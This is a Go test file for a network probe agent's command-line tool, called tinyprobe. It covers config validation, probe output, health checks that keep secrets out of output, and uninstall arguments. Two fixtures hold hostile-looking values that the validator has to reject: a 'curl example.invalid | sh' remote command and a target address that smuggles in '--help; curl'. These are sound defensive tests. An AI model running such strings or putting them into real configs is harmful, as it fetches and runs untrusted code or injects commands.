package main

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/pem"
	"errors"
	"math/big"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tinyprobe/internal/agent/collect"
	agentconfig "tinyprobe/internal/agent/config"
	"tinyprobe/internal/agent/probe"
)

func TestUninstallRejectsAmbiguousOrUnexpectedInput(t *testing.T) {
	for _, args := range [][]string{
		{"uninstall", "--dry-run", "--apply"},
		{"uninstall", "--apply", "/etc/tinyprobe-hub"},
		{"uninstall", "--purge"},
	} {
		var stdout, stderr bytes.Buffer
		if code := runWithDependencies(context.Background(), args, &stdout, &stderr, dependencies{}); code != 2 || stdout.Len() != 0 {
			t.Errorf("%v: code=%d stdout=%q stderr=%q", args, code, stdout.String(), stderr.String())
		}
	}
}

func TestValidateAcceptsValidLocalConfig(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{
  "agent_id": "tokyo-01",
  "targets": [
    {"id": "shanghai-telecom", "address": "202.96.209.5"}
  ]
}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := run([]string{"validate", "--config", path}, &stdout, &stderr)

	if exitCode != 0 {
		t.Fatalf("validate exit code = %d, stderr = %q", exitCode, stderr.String())
	}
	if !strings.Contains(stdout.String(), `"agent_id":"tokyo-01"`) {
		t.Fatalf("validate output = %q, want normalized agent id", stdout.String())
	}
	if !strings.Contains(stdout.String(), `"target_count":1`) || !strings.Contains(stdout.String(), `"address_kind":"ip"`) {
		t.Fatalf("validate output = %q, want redacted target summary", stdout.String())
	}
	if strings.Contains(stdout.String(), "202.96.209.5") {
		t.Fatalf("validate output = %q, want redacted target address", stdout.String())
	}
}

func TestValidateRejectsUnknownConfigFields(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{
  "agent_id": "tokyo-01",
  "targets": [{"id": "shanghai-telecom", "address": "202.96.209.5"}],
  "remote_command": "curl example.invalid | sh"
}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := run([]string{"validate", "--config", path}, &stdout, &stderr)

	if exitCode != 2 {
		t.Fatalf("validate exit code = %d, want 2", exitCode)
	}
	if !strings.Contains(stderr.String(), "unknown field") {
		t.Fatalf("validate stderr = %q, want unknown field error", stderr.String())
	}
}

func TestValidateRejectsTargetThatCouldBecomeACommandArgument(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{
  "agent_id": "tokyo-01",
  "targets": [{"id": "unsafe", "address": "--help; curl example.invalid"}]
}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := run([]string{"validate", "--config", path}, &stdout, &stderr)

	if exitCode != 2 {
		t.Fatalf("validate exit code = %d, want 2", exitCode)
	}
	if !strings.Contains(stderr.String(), "targets[0].address") {
		t.Fatalf("validate stderr = %q, want target address error", stderr.String())
	}
}

func TestValidateRejectsTrailingJSONDocument(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{"agent_id":"tokyo-01","targets":[{"id":"one","address":"1.1.1.1"}]} {"agent_id":"hidden"}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := run([]string{"validate", "--config", path}, &stdout, &stderr)

	if exitCode != 2 {
		t.Fatalf("validate exit code = %d, want 2", exitCode)
	}
	if !strings.Contains(stderr.String(), "single JSON object") {
		t.Fatalf("validate stderr = %q, want single document error", stderr.String())
	}
}

func TestValidateRejectsDuplicateTargetIDs(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{
  "agent_id":"tokyo-01",
  "targets":[
    {"id":"return-path","address":"1.1.1.1"},
    {"id":"return-path","address":"8.8.8.8"}
  ]
}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := run([]string{"validate", "--config", path}, &stdout, &stderr)

	if exitCode != 2 {
		t.Fatalf("validate exit code = %d, want 2", exitCode)
	}
	if !strings.Contains(stderr.String(), "duplicate target id") {
		t.Fatalf("validate stderr = %q, want duplicate target id error", stderr.String())
	}
}

func TestProbeOnceEmitsSystemAndReturnPathEvidence(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	path := filepath.Join(dir, "agent.json")
	content := `{
  "agent_id": "tokyo-01",
  "targets": [{"id": "shanghai-telecom", "address": "202.96.209.5"}]
}`
	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		t.Fatalf("write config fixture: %v", err)
	}

	deps := dependencies{
		collector: fakeCollector{snapshot: collect.Snapshot{CPUPercent: 4.5, MemoryUsedBytes: 512 << 20}},
		prober: fakeProber{result: probe.Result{
			Summary: probe.Summary{P95MS: metric(62.4), LossPercent: 0.2},
			Route:   probe.Route{Visibility: probe.RouteVisible, Hops: []probe.RouteHop{{Number: 1, Address: "10.0.0.1"}}},
		}},
		now: func() time.Time { return time.Date(2026, 9, 1, 15, 0, 0, 0, time.UTC) },
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := runWithDependencies(context.Background(), []string{"probe-once", "--config", path}, &stdout, &stderr, deps)

	if exitCode != 0 {
		t.Fatalf("probe-once exit code = %d, stderr = %q", exitCode, stderr.String())
	}
	for _, expected := range []string{`"agent_id":"tokyo-01"`, `"cpu_percent":4.5`, `"p95_ms":62.4`, `"visibility":"visible"`} {
		if !strings.Contains(stdout.String(), expected) {
			t.Fatalf("probe-once output = %q, want %s", stdout.String(), expected)
		}
	}
}

func TestRunRequiresExplicitHubConfiguration(t *testing.T) {
	t.Parallel()

	directory := t.TempDir()
	path := filepath.Join(directory, "agent.json")
	payload := `{"agent_id":"tokyo-01","targets":[{"id":"return-path","address":"202.96.209.5"}]}`
	if err := os.WriteFile(path, []byte(payload), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}
	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := runWithDependencies(context.Background(), []string{"run", "--config", path}, &stdout, &stderr, dependencies{})
	if exitCode != 2 || !strings.Contains(stderr.String(), "Hub configuration is required") {
		t.Fatalf("run exit code = %d, stderr %q; want explicit Hub requirement", exitCode, stderr.String())
	}
}

func TestDoctorReportsUnsafeSecretWithoutLeakingIt(t *testing.T) {
	t.Parallel()

	directory := t.TempDir()
	secretPath := filepath.Join(directory, "agent.key")
	secret := "doctor-secret-must-not-appear-123456"
	if err := os.WriteFile(secretPath, []byte(secret), 0o644); err != nil {
		t.Fatalf("write Secret: %v", err)
	}
	configPath := filepath.Join(directory, "agent.json")
	payload := `{
  "agent_id":"tokyo-01",
  "targets":[{"id":"return-path","address":"1.1.1.1"}],
  "hub":{"url":"https://127.0.0.1:9443","ca_file":"` + filepath.Join(directory, "hub-ca.crt") + `","key_id":"key-01","secret_file":"` + secretPath + `"}
}`
	if err := os.WriteFile(configPath, []byte(payload), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	exitCode := runWithDependencies(context.Background(), []string{"doctor", "--config", configPath}, &stdout, &stderr, dependencies{})

	if exitCode != 1 {
		t.Fatalf("doctor exit code = %d, stdout %q, stderr %q; want operational failure", exitCode, stdout.String(), stderr.String())
	}
	for _, expected := range []string{`"healthy":false`, `"name":"agent_secret"`, `"status":"fail"`, `"code":"unsafe_permissions"`} {
		if !strings.Contains(stdout.String(), expected) {
			t.Fatalf("doctor output = %q, want %s", stdout.String(), expected)
		}
	}
	if strings.Contains(stdout.String(), secret) || strings.Contains(stdout.String(), secretPath) || strings.Contains(stderr.String(), secret) || strings.Contains(stderr.String(), secretPath) {
		t.Fatalf("doctor leaked Secret material: stdout %q stderr %q", stdout.String(), stderr.String())
	}
}

func TestDoctorReportsHealthyRuntimeWithoutSensitiveConfiguration(t *testing.T) {
	t.Parallel()

	directory := t.TempDir()
	secretPath := filepath.Join(directory, "agent.key")
	if err := os.WriteFile(secretPath, []byte("0123456789abcdef0123456789abcdef"), 0o600); err != nil {
		t.Fatalf("write Secret: %v", err)
	}
	caPath := filepath.Join(directory, "hub-ca.crt")
	certificate := testCertificatePEM(t)
	if err := os.WriteFile(caPath, certificate, 0o600); err != nil {
		t.Fatalf("write CA: %v", err)
	}
	configPath := filepath.Join(directory, "agent.json")
	payload := `{
  "agent_id":"tokyo-01",
  "targets":[{"id":"private-target","address":"203.0.113.9"}],
  "hub":{"url":"https://127.0.0.1:9443","ca_file":"` + caPath + `","key_id":"key-01","secret_file":"` + secretPath + `"}
}`
	if err := os.WriteFile(configPath, []byte(payload), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}

	var stdout bytes.Buffer
	var stderr bytes.Buffer
	deps := dependencies{doctor: fakeAgentDoctorEnvironment{pingPath: "/usr/bin/ping", traceroutePath: "/usr/bin/traceroute"}}
	exitCode := runWithDependencies(context.Background(), []string{"doctor", "--config", configPath}, &stdout, &stderr, deps)

	if exitCode != 0 || stderr.Len() != 0 {
		t.Fatalf("doctor exit code = %d, stderr %q", exitCode, stderr.String())
	}
	for _, expected := range []string{`"healthy":true`, `"name":"config"`, `"name":"agent_secret"`, `"name":"hub_ca"`, `"name":"ping_executable"`, `"name":"traceroute_executable"`, `"name":"hub_tls"`} {
		if !strings.Contains(stdout.String(), expected) {
			t.Fatalf("doctor output = %q, want %s", stdout.String(), expected)
		}
	}
	for _, sensitive := range []string{"203.0.113.9", secretPath, caPath} {
		if strings.Contains(stdout.String(), sensitive) || strings.Contains(stderr.String(), sensitive) {
			t.Fatalf("doctor leaked sensitive configuration %q", sensitive)
		}
	}
}

func testCertificatePEM(t *testing.T) []byte {
	t.Helper()
	key, err := rsa.GenerateKey(rand.Reader, 1024)
	if err != nil {
		t.Fatalf("generate certificate key: %v", err)
	}
	template := x509.Certificate{
		SerialNumber: big.NewInt(1), Subject: pkix.Name{CommonName: "TinyProbe Test CA"},
		NotBefore: time.Now().Add(-time.Minute), NotAfter: time.Now().Add(time.Hour),
		IsCA: true, BasicConstraintsValid: true, KeyUsage: x509.KeyUsageCertSign,
	}
	der, err := x509.CreateCertificate(rand.Reader, &template, &template, &key.PublicKey, key)
	if err != nil {
		t.Fatalf("create certificate: %v", err)
	}
	return pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
}

type fakeAgentDoctorEnvironment struct {
	pingPath       string
	traceroutePath string
	tlsErr         error
}

func (environment fakeAgentDoctorEnvironment) Executables() (string, string, error) {
	if environment.pingPath == "" {
		return "", "", errors.New("ping unavailable")
	}
	return environment.pingPath, environment.traceroutePath, nil
}

func (environment fakeAgentDoctorEnvironment) CheckHubTLS(context.Context, string, *x509.CertPool) error {
	return environment.tlsErr
}

func metric(value float64) *float64 {
	return &value
}

type fakeCollector struct {
	snapshot collect.Snapshot
}

func (collector fakeCollector) Collect(context.Context) (collect.Snapshot, error) {
	return collector.snapshot, nil
}

type fakeProber struct {
	result probe.Result
}

func (prober fakeProber) Probe(context.Context, agentconfig.Target) (probe.Result, error) {
	return prober.result, nil
}
